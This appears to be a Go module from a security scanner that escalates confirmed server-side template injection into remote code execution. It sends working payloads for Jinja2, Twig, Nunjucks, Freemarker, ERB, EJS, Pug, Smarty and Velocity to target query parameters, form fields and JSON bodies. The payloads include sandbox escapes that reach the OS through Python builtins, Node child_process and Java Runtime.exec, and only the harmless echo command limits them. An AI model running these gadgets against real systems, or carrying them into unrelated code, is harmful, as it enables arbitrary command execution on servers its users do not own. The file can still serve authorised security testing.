// This file covers escalating a CONFIRMED SSTI finding (the math-based
// technique in ssti.go already proved the engine evaluates injected
// expressions) into full remote code execution, for the handful of
// template-syntax families with a well-established, single-expression,
// non-destructive payload -- an `echo`/`system` call that prints a
// distinctive value, the same "prove it, don't guess" bar this
// project's other RCE-escalation checks (`lfirce`) already hold to.
//
// Only attempted for families where a reliable, engine-specific
// payload is well documented and doesn't depend on guessing an index/
// context that varies by version (a common problem with some published
// SSTI-to-RCE payloads, e.g. Python class-hierarchy `__subclasses__()`
// index tricks, or a Velocity payload assuming a `$class` variable is
// already in scope from elsewhere in the template) -- Smarty and
// Velocity are deliberately left at "confirmed SSTI only, verify
// manually" for exactly that reason.
package ssti

import (
	"bytes"
	"context"
	"crypto/rand"
	"encoding/hex"
	"encoding/json"
	"fmt"
	"html"
	"math/big"
	"net/http"
	"net/url"
	"strconv"
	"strings"
)

// commandActuallyRan reports whether respBody shows real evidence the
// injected command executed, not just that the raw payload was
// reflected back as inert text (which trivially contains the marker
// too, as a substring of the payload string itself -- caught live by
// this package's own test: a fixture that reflects unrecognized input
// verbatim, with NO real command execution, still "matched" under a
// bare marker-substring check). Strips every literal occurrence of the
// injected payload from respBody first, then checks whether the marker
// still remains.
//
// Only used for the Freemarker entry below: freemarker.template.
// utility.Execute spawns a REAL process directly (Java's Runtime.exec,
// no shell involved), so it can't be given a "$((a*b))" shell-
// arithmetic expression to evaluate the way this file's other engines
// can (see arithmeticEchoConfirmed) -- there's no shell there to
// expand it, so Execute("echo $((a*b))") would just print the literal
// text "$((a*b))". Every other entry here uses arithmeticEchoConfirmed
// instead, which needs no reflection-stripping at all.
func commandActuallyRan(respBody, marker, payload string) bool {
	stripped := strings.ReplaceAll(respBody, payload, "")
	encoded := url.QueryEscape(payload)
	stripped = strings.ReplaceAll(stripped, encoded, "")
	stripped = strings.ReplaceAll(stripped, strings.ReplaceAll(encoded, "+", "%20"), "")
	stripped = strings.ReplaceAll(stripped, html.EscapeString(payload), "")
	stripped = strings.ReplaceAll(stripped, alphanumericOnly(payload), "")
	return strings.Contains(stripped, marker)
}

// arithmeticEchoConfirmed reports whether expected (the decimal
// product a real shell would print for "echo $((a*b))") shows up
// verbatim in respBody. Used for every engine in this file that
// genuinely invokes a shell under the hood (Python's os.popen, PHP's
// system() via Twig's filter trick, Ruby's system() with shell
// metacharacters present) -- unlike commandActuallyRan's reflection-
// stripping approach, this needs none at all: payload only ever
// contains the two OPERANDS as separate digit groups, so no raw/
// encoded/escaped copy of payload can ever contain the PRODUCT's own
// digit sequence. Replaces a real false-positive class this package
// used to guard against one encoding at a time (see cmdinjection's
// markerecho.go, where this technique was first proven, for the full
// history: a live FP on gdc-tech.com survived every strip
// commandActuallyRan had because the app HTML-escaped a quote using
// the named &quot; entity, not Go's own numeric &#34;).
func arithmeticEchoConfirmed(respBody, expected, payload string) bool {
	if expected == "" || strings.Contains(payload, expected) {
		return false
	}
	return strings.Contains(respBody, expected)
}

// alphanumericOnly returns s with every character that isn't an ASCII
// letter or digit removed.
func alphanumericOnly(s string) string {
	return strings.Map(func(r rune) rune {
		if (r >= 'a' && r <= 'z') || (r >= 'A' && r <= 'Z') || (r >= '0' && r <= '9') {
			return r
		}
		return -1
	}, s)
}

func randomRCEMarker() string {
	b := make([]byte, 6)
	if _, err := rand.Read(b); err != nil {
		return "bbtool-ssti-rce-fallback"
	}
	return "BBTOOL-SSTI-RCE-" + hex.EncodeToString(b)
}

// arithmeticMarker builds a shell-arithmetic expression to inject
// ("$((a*b))") and the decimal string of its product -- see
// arithmeticEchoConfirmed's doc comment for why this is used instead
// of a plain random marker for every engine that genuinely invokes a
// shell.
func arithmeticMarker() (expr, expected string) {
	pick := func() int {
		n, err := rand.Int(rand.Reader, big.NewInt(9000))
		if err != nil {
			return 1234
		}
		return 1000 + int(n.Int64())
	}
	a, b := pick(), pick()
	return fmt.Sprintf("$((%d*%d))", a, b), strconv.Itoa(a * b)
}

// rceEscalationEntry pairs a family's engine-specific payload builder
// with which confirmation technique it needs: useArithmetic=true means
// build receives a "$((a*b))" shell-arithmetic expression and gets
// confirmed via arithmeticEchoConfirmed (every engine that genuinely
// invokes a shell); false means build receives a plain random-string
// marker and gets confirmed via commandActuallyRan's reflection-
// stripping check (only Freemarker's Execute() below, which spawns a
// process directly with no shell to evaluate an arithmetic expression).
type rceEscalationEntry struct {
	useArithmetic bool
	build         func(token string) string
}

// rceEscalationPayloads maps a payloadFamily's name to one or more
// engine-specific RCE payload builders to try, in order, once that
// family's math-confirmation already succeeded. A family can map to
// several real engines sharing the same bracket syntax (Jinja2 and
// Twig both use {{ }}), so more than one payload is tried per family.
var rceEscalationPayloads = map[string][]rceEscalationEntry{
	"Jinja2/Twig/Django-template-style {{ }}": {
		// Jinja2 (Python) -- walks from a bound method's __globals__ to
		// the real os module via __builtins__, a well-established
		// payload that works without guessing any __subclasses__() index.
		// os.popen spawns a real /bin/sh -c, so shell-arithmetic
		// expansion genuinely evaluates.
		{useArithmetic: true, build: func(expr string) string {
			return fmt.Sprintf(`{{ self.__init__.__globals__.__builtins__.__import__('os').popen('echo %s').read() }}`, expr)
		}},
		// Twig (PHP) -- the filter-chaining trick: passes the string
		// through PHP's own system() as if it were a Twig filter. PHP's
		// system() also spawns a real shell.
		{useArithmetic: true, build: func(expr string) string {
			return fmt.Sprintf(`{{['echo %s']|filter('system')}}`, expr)
		}},
		// Nunjucks (Node.js) shares this same {{ }} delimiter and also
		// evaluates arithmetic inline, so it already matched the plain
		// math-confirmation payload above. range.constructor resolves to
		// the native Function constructor (range is one of Nunjucks' own
		// built-in globals; a function's .constructor is always Function
		// regardless of what calling the function itself returns) -- a
		// documented Nunjucks sandbox-escape that builds and immediately
		// invokes a new Function whose body reaches global.process the
		// same way the EJS entry below does. execSync spawns a real
		// shell, so shell-arithmetic expansion genuinely evaluates here
		// too.
		{useArithmetic: true, build: func(expr string) string {
			return fmt.Sprintf(`{{range.constructor("return global.process.mainModule.require('child_process').execSync('echo %s').toString()")()}}`, expr)
		}},
	},
	"Freemarker/JSP-EL/Velocity-style ${ }": {
		// Freemarker (Java) -- freemarker.template.utility.Execute is a
		// built-in utility class specifically for running a system
		// command; needs no target-specific class/package knowledge.
		// Spawns the process directly (Runtime.exec), no shell -- a
		// plain marker word is genuinely the right technique here, not
		// a shell-arithmetic expression it has no shell to evaluate.
		{useArithmetic: false, build: func(marker string) string {
			return fmt.Sprintf(`<#assign ex="freemarker.template.utility.Execute"?new()>${ex("echo %s")}`, marker)
		}},
	},
	"ERB (Ruby) <%= %>": {
		// Ruby's system(single_string) invokes /bin/sh -c whenever the
		// string contains shell metacharacters (which "echo $((a*b))"
		// does), so shell-arithmetic expansion genuinely evaluates here.
		{useArithmetic: true, build: func(expr string) string {
			return fmt.Sprintf(`<%%= system("echo %s") %%>`, expr)
		}},
		// EJS (Node.js) shares the exact same <%= %> delimiter, so a
		// real EJS target also matched the plain math-confirmation
		// payload above. global.process is reachable from inside an EJS
		// expression even when the app's own scope doesn't expose
		// "process" or "require" directly (process is a real Node
		// global, not a module-scoped binding) -- a documented Node SSTI
		// sandbox-escape technique, not Ruby-specific. execSync spawns a
		// real shell, so shell-arithmetic expansion genuinely evaluates
		// here too; .toString() turns the returned Buffer into the
		// decimal text this package's arithmeticEchoConfirmed looks for.
		{useArithmetic: true, build: func(expr string) string {
			return fmt.Sprintf(`<%%= global.process.mainModule.require('child_process').execSync('echo %s').toString() %%>`, expr)
		}},
	},
	// Pug/Jade (Node.js) compiles #{ } into a JS expression and already
	// matched the plain math-confirmation payload under its own family
	// in ssti.go (a dedicated family, not shared with any other engine's
	// delimiter). Same global.process sandbox-escape technique as the
	// EJS/Nunjucks entries above; execSync spawns a real shell, so
	// shell-arithmetic expansion genuinely evaluates here too.
	"Pug/Jade JS-expression-style #{ }": {
		{useArithmetic: true, build: func(expr string) string {
			return fmt.Sprintf(`#{global.process.mainModule.require('child_process').execSync('echo %s').toString()}`, expr)
		}},
	},
}

// aggressiveRCEEscalationPayloads holds the Smarty and Velocity RCE
// gadgets that are ONLY attempted when the caller passes aggressive=true
// (scope.EnableAggressiveExploit). These two engines are deliberately
// kept out of the always-on rceEscalationPayloads above because their
// reliable gadgets are version/deployment-dependent (Smarty's {php} tag
// was removed in 3.1, and whether a modifier runs as a raw PHP function
// depends on whether a Security policy is set; Velocity's class-walk
// reach to java.lang.Runtime depends on the engine version and whether
// Velocity Tools' ClassTool is in scope) -- so they will frequently NOT
// fire, which is correct, not a bug. With aggressive=false this map is
// never consulted, so the module's default behavior is byte-for-byte
// unchanged (Smarty/Velocity stay at "confirmed SSTI, verify manually").
//
// Every entry still obeys this package's FP-safe-by-design confirmation
// bar: a Smarty gadget echoes a shell-arithmetic product (shell_exec/
// system genuinely spawn /bin/sh, so arithmeticEchoConfirmed applies,
// identical to the Jinja2/Twig/ERB entries above), and a Velocity gadget
// echoes a plain random marker confirmed by commandActuallyRan's
// reflection-stripping (Java's Runtime.exec spawns the process DIRECTLY
// with no shell, so a "$((a*b))" expression would never expand -- the
// exact same reason the Freemarker entry above uses a plain marker
// instead of a shell-arithmetic one). Exploited:true is still only ever
// set on real evaluated output, never on reflection or mere acceptance.
var aggressiveRCEEscalationPayloads = map[string][]rceEscalationEntry{
	"Smarty { }": {
		// Smarty < 3.1: the {php} tag ran raw PHP inline. shell_exec
		// spawns a real /bin/sh -c, so the arithmetic expansion evaluates.
		{useArithmetic: true, build: func(expr string) string {
			return fmt.Sprintf(`{php}echo shell_exec("echo %s");{/php}`, expr)
		}},
		// Smarty 3.1+ with no Security policy set: a modifier is applied
		// as a direct PHP function call, so piping a string through
		// shell_exec runs it -- a documented Smarty SSTI->RCE that needs
		// no {php} tag. This is the practical stand-in for the
		// {function}/{$smarty.template_object}/self:: sandbox-escape
		// family: those published escapes mostly reach a FILE READ
		// (self::getStreamVariable) or a file WRITE (Smarty_Internal_
		// Write_File::writeFile, a webshell drop) -- neither can produce
		// the unique computed-product echo this package requires for an
		// FP-safe RCE confirmation, and a file write is barred by the
		// benign-only constraint, so the modifier-as-PHP-function form is
		// used instead.
		{useArithmetic: true, build: func(expr string) string {
			return fmt.Sprintf(`{"echo %s"|shell_exec}`, expr)
		}},
		// system() exposed as a callable (a registered PHP function /
		// plugin) -- another documented Smarty gadget; system() also
		// spawns a real shell.
		{useArithmetic: true, build: func(expr string) string {
			return fmt.Sprintf(`{system("echo %s")}`, expr)
		}},
	},
	"Velocity #set": {
		// Classic Velocity sandbox escape: walk from a bound String
		// instance's getClass() to java.lang.Runtime, exec the real echo
		// binary, then read the process's stdout back through a Scanner so
		// the marker actually lands in the response. Runtime.exec spawns
		// the process directly (no shell), so a plain random marker +
		// reflection-stripping confirmation is used, exactly like the
		// Freemarker entry above -- a "$((a*b))" expression would print
		// literally, never expand.
		{useArithmetic: false, build: func(marker string) string {
			return fmt.Sprintf(`#set($x="")`+
				`#set($rt=$x.getClass().forName("java.lang.Runtime"))`+
				`#set($proc=$rt.getMethod("getRuntime").invoke(null).exec("echo %s"))`+
				`#set($is=$proc.getInputStream())`+
				`#set($sc=$x.getClass().forName("java.util.Scanner").getConstructor($x.getClass().forName("java.io.InputStream")).newInstance($is).useDelimiter("\A"))`+
				`$sc.next()`, marker)
		}},
		// Variant for apps that expose Velocity Tools' ClassTool as $class
		// (common in older Velocity deployments) -- same direct-exec +
		// Scanner readout of the marker.
		{useArithmetic: false, build: func(marker string) string {
			return fmt.Sprintf(`#set($rt=$class.inspect("java.lang.Runtime").type)`+
				`#set($proc=$rt.getRuntime().exec("echo %s"))`+
				`#set($sc=$class.inspect("java.util.Scanner").type.getConstructor($class.inspect("java.io.InputStream").type).newInstance($proc.getInputStream()).useDelimiter("\A"))`+
				`$sc.next()`, marker)
		}},
	},
}

// escalationEntries returns the RCE-escalation payloads to try for
// famName: always the default (always-on) set, plus the aggressive-only
// Smarty/Velocity gadgets when aggressive is set. With aggressive=false
// this is identical to a plain rceEscalationPayloads[famName] lookup, so
// the default code path is unchanged.
func escalationEntries(famName string, aggressive bool) []rceEscalationEntry {
	entries := rceEscalationPayloads[famName]
	if aggressive {
		if extra, ok := aggressiveRCEEscalationPayloads[famName]; ok {
			combined := make([]rceEscalationEntry, 0, len(entries)+len(extra))
			combined = append(combined, entries...)
			combined = append(combined, extra...)
			return combined
		}
	}
	return entries
}

// escalateQueryParamRCE tries every RCE payload registered for fam
// (there may be none, if fam has no reliable escalation payload) in
// the same query parameter that already confirmed SSTI, stopping at
// the first response containing real evidence of execution. Returns
// nil if fam has no registered payload or none of them land --
// callers fall back to reporting the plain confirmed-SSTI finding in
// that case.
func escalateQueryParamRCE(ctx context.Context, client *http.Client, u *url.URL, vals url.Values, name string, fam payloadFamily, aggressive bool, onAttempt func(string)) *Finding {
	entries := escalationEntries(fam.name, aggressive)
	if len(entries) == 0 {
		return nil
	}
	for _, entry := range entries {
		if ctx.Err() != nil {
			return nil
		}
		token, expected := rceToken(entry)
		payload := entry.build(token)
		testVals := url.Values{}
		for k, v := range vals {
			testVals[k] = v
		}
		testVals.Set(name, payload)
		testURL := *u
		testURL.RawQuery = testVals.Encode()

		if onAttempt != nil {
			onAttempt("SSTI confirmed in " + name + " -- attempting RCE escalation at " + u.String())
		}
		respBody, raw, err := fetch(ctx, client, http.MethodGet, testURL.String(), nil, "")
		if err != nil || !rceConfirmed(entry, respBody, token, expected, payload) {
			continue
		}
		f := buildRCEEscalationFinding(name, "query parameter", testURL.String(), payload, confirmationValue(entry, token, expected), raw)
		return &f
	}
	return nil
}

// escalateFormFieldRCE mirrors escalateQueryParamRCE for a form field.
func escalateFormFieldRCE(ctx context.Context, client *http.Client, actionURL, method string, baseline map[string]string, field string, fam payloadFamily, aggressive bool, onAttempt func(string)) *Finding {
	entries := escalationEntries(fam.name, aggressive)
	if len(entries) == 0 {
		return nil
	}
	for _, entry := range entries {
		if ctx.Err() != nil {
			return nil
		}
		token, expected := rceToken(entry)
		payload := entry.build(token)
		attempt := map[string]string{}
		for k, v := range baseline {
			attempt[k] = v
		}
		attempt[field] = payload
		data := url.Values{}
		for k, v := range attempt {
			data.Set(k, v)
		}

		if onAttempt != nil {
			onAttempt("SSTI confirmed in " + field + " -- attempting RCE escalation at " + actionURL)
		}
		var respBody, raw string
		var err error
		if method == http.MethodGet {
			respBody, raw, err = fetch(ctx, client, http.MethodGet, actionURL+"?"+data.Encode(), nil, "")
		} else {
			respBody, raw, err = fetch(ctx, client, method, actionURL, strings.NewReader(data.Encode()), "application/x-www-form-urlencoded")
		}
		if err != nil || !rceConfirmed(entry, respBody, token, expected, payload) {
			continue
		}
		f := buildRCEEscalationFinding(field, "field", actionURL, payload, confirmationValue(entry, token, expected), raw)
		return &f
	}
	return nil
}

// escalateJSONFieldRCE mirrors escalateFormFieldRCE for a documented API
// endpoint's own JSON body field -- see TestAPIEndpoint's own doc
// comment for why this delivery channel needed its own escalation path
// rather than reusing the form-urlencoded one.
func escalateJSONFieldRCE(ctx context.Context, client *http.Client, actionURL, method string, baseline map[string]string, field string, fam payloadFamily, aggressive bool, onAttempt func(string)) *Finding {
	entries := escalationEntries(fam.name, aggressive)
	if len(entries) == 0 {
		return nil
	}
	for _, entry := range entries {
		if ctx.Err() != nil {
			return nil
		}
		token, expected := rceToken(entry)
		payload := entry.build(token)
		attempt := map[string]string{}
		for k, v := range baseline {
			attempt[k] = v
		}
		attempt[field] = payload
		raw, jerr := json.Marshal(attempt)
		if jerr != nil {
			continue
		}

		if onAttempt != nil {
			onAttempt("SSTI confirmed in JSON field " + field + " -- attempting RCE escalation at " + actionURL)
		}
		respBody, rawReq, err := fetch(ctx, client, method, actionURL, bytes.NewReader(raw), "application/json")
		if err != nil || !rceConfirmed(entry, respBody, token, expected, payload) {
			continue
		}
		f := buildRCEEscalationFinding(field, "JSON field", actionURL, payload, confirmationValue(entry, token, expected), rawReq)
		return &f
	}
	return nil
}

// rceToken generates the fresh per-attempt token this entry's build
// function expects: an arithmetic expression for a shell-backed
// engine, or a plain random marker string for Freemarker's direct-
// process-spawn Execute().
func rceToken(entry rceEscalationEntry) (token, expected string) {
	if entry.useArithmetic {
		return arithmeticMarker()
	}
	m := randomRCEMarker()
	return m, m
}

func rceConfirmed(entry rceEscalationEntry, respBody, token, expected, payload string) bool {
	if entry.useArithmetic {
		return arithmeticEchoConfirmed(respBody, expected, payload)
	}
	return commandActuallyRan(respBody, token, payload)
}

func confirmationValue(entry rceEscalationEntry, token, expected string) string {
	if entry.useArithmetic {
		return expected
	}
	return token
}

// buildRCEEscalationFinding upgrades an already-confirmed SSTI finding
// into a Critical, confirmed-RCE one -- same URL/RawRequest the
// escalation attempt itself used, so the evidence points at the exact
// request that ran a real command.
func buildRCEEscalationFinding(paramOrField, locationDesc, targetURL, payload, confirmValue, rawReq string) Finding {
	return Finding{
		Title:    "Remote code execution via SSTI confirmed in " + locationDesc + " " + paramOrField,
		Severity: SeverityCritical, Exploited: true,
		Description: fmt.Sprintf("Server-Side Template Injection in %s %q was already confirmed via a math expression; "+
			"escalating with a real engine-specific payload (%s) made the server run an actual command and return "+
			"%q in the response -- confirmed remote code execution, not just template evaluation, "+
			"with the same privileges as the server process.",
			locationDesc, paramOrField, payload, confirmValue),
		Evidence: fmt.Sprintf("%s -> response contained %q", payload, confirmValue),
		URL:      targetURL, RawRequest: rawReq,
	}
}
